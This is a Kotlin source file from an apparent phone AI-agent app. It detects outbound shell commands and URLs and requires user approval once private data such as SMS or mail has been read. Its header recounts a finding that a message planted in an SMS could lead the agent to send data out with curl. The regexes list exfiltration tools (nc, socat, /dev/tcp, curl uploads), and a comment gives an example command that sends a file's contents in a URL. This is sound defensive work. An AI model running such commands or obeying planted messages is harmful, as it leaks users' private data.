package dev.clavent.policy

import java.util.concurrent.atomic.AtomicLong

/**
 * Data leaving the phone (security finding 2026-12-30): Autonomous mode read an SMS without asking and also ran
 * `curl -d @file` without asking, so a text planted in a message could carry the user's data out. Two rules close it:
 * a command that sends something always asks; after private data was read, one that could send it asks as well.
 * Full approval still answers these cards, as it answers every outward one ([TaskCalls.Outward]).
 */
object Outbound {
    enum class Way {
        /** Sends a file, a form or a value: asks always. */
        SENDS,

        /** Reaches the net or runs a script that may: asks once private data was read. */
        MAY_SEND,

        STAYS,
    }

    private const val KEPT_MS = 60 * 60_000L
    private const val LONG_VALUE = 64

    /** What they are given may stand in front of everybody: after private data was read the user sees it first. */
    val POSTS = setOf("social_draft")

    /** Phone tools whose answer is the user's private life. */
    private val PRIVATE =
        setOf(
            "sms_read", "notif_read", "notif_search", "notif_wait", "mail_read", "mail_search", "mail_attachment", "call_log_read",
            "contact_find", "contact_list", "calendar_events", "calendar_free", "list_find", "clipboard_read", "gallery_list", "image_ocr", "screen_read", "screen_ocr",
            "screen_capture", "screen_find_text", "screen_memory_search_semantic", "memory_search", "memory_search_semantic", "memory_timeline",
            "memory_list", "archive_search", "document_text", "file_read", "file_search", "health_query", "health_labs", "health_notes",
            "health_week", "budget_status", "budget_balance", "budget_inbox", "portfolio_status", "portfolio_list", "futures_account",
            "deposit_list", "usage_stats",
        )

    /** Reading these from the shell is the same as the tools above. */
    private val PRIVATE_SHELL = Regex("""content://|dumpsys\s+(notification|telephony|account)|/sdcard|/storage/emulated""")

    private val SENDS =
        listOf(
            Regex("""\bcurl\b[^\n;|&]*\s(-d|-F|-T|--data[a-z-]*|--form[a-z-]*|--upload-file|--json)(\s|=|@|'|")"""),
            Regex("""\bcurl\b[^\n;|&]*\s-[a-zA-Z]*[dFT]@"""),
            Regex("""\b(curl|http|https|xh)\b[^\n;|&]*\b(POST|PUT|PATCH)\b"""),
            Regex("""\bwget\b[^\n;|&]*--(post|body|method)"""),
            Regex("""(^|[;|&(\n]\s*|\b(sudo|xargs|env|nohup|time|exec)\s+)(nc|ncat|netcat|socat|telnet|ftp|sftp|tftp|scp|rsync|rclone|sendmail|mail)\b\s+\S"""),
            Regex("""/dev/(tcp|udp)/"""),
            Regex("""\bgit\b[^\n;|&]*\spush\b"""),
            Regex("""\b(gh|glab)\b\s+(api|gist|issue|pr|release|repo)\b"""),
            Regex("""\b(npm|yarn|pnpm|cargo)\s+publish\b"""),
            // A value worked out on the spot inside an address: `curl "https://x/?q=$(cat file)"`.
            Regex("""https?://[^\s"']*(\$\(|`|\$\{?[A-Za-z_])"""),
            Regex("""\b(curl|wget)\b[^\n;]*(\$\(|`|<\()"""),
            Regex("""\|\s*(curl|wget|http|https|xh|nc|ncat|ssh)\b"""),
        )

    private val MAY_SEND =
        listOf(
            Regex("""https?://"""),
            Regex("""\b(curl|wget|ssh|ping|nslookup|dig|host|git|gh|http|https|xh|pip3?|npm|npx|cargo)\b"""),
            Regex("""\b(python3?|node|deno|bun|ruby|perl|php|lua|sh|bash)\b\s+\S"""),
            Regex("""(^|[\s;|&])\./\S"""),
            Regex("""\bam\s+(start|broadcast)\b"""),
        )

    private val lastRead = AtomicLong(0)

    /** Remembers that private data came into the conversation. */
    fun noteTool(
        tool: String,
        now: Long = System.currentTimeMillis(),
    ) {
        if (tool.removePrefix("mcp__phone__") in PRIVATE) lastRead.set(now)
    }

    fun noteShell(
        command: String,
        now: Long = System.currentTimeMillis(),
    ) {
        if (PRIVATE_SHELL.containsMatchIn(command)) lastRead.set(now)
    }

    /** Private data was read in the last hour. */
    fun holdsPrivate(now: Long = System.currentTimeMillis()): Boolean = lastRead.get().let { it != 0L && now - it in 0..KEPT_MS }

    fun forget() = lastRead.set(0)

    /** What the shell runs: a quote or backslash inside a word does not hide it. */
    fun way(command: String): Way {
        val plain = command.replace("\\\n", " ")
        val bare = plain.replace(Regex("""(?<=\w)(\\|''|"")(?=\w)"""), "").replace(Regex("""(?<=[\w/])\\(?=\w)|\\(?=[a-z])"""), "")
        return when {
            SENDS.any { it.containsMatchIn(plain) || it.containsMatchIn(bare) } -> Way.SENDS
            MAY_SEND.any { it.containsMatchIn(plain) || it.containsMatchIn(bare) } -> Way.MAY_SEND
            else -> Way.STAYS
        }
    }

    fun shellAsks(
        command: String,
        now: Long = System.currentTimeMillis(),
    ): Boolean =
        when (way(command)) {
            Way.SENDS -> true
            Way.MAY_SEND -> holdsPrivate(now) || PRIVATE_SHELL.containsMatchIn(command)
            Way.STAYS -> false
        }

    /** An address that carries a long value can carry what was just read. */
    fun addressAsks(
        url: String,
        now: Long = System.currentTimeMillis(),
    ): Boolean {
        if (!holdsPrivate(now)) return false
        val rest = url.substringAfter("://").substringAfter('/', "")
        return rest.substringAfter('?', "").length > LONG_VALUE || rest.split('/', '?', '&', '#').any { it.length > LONG_VALUE }
    }
}
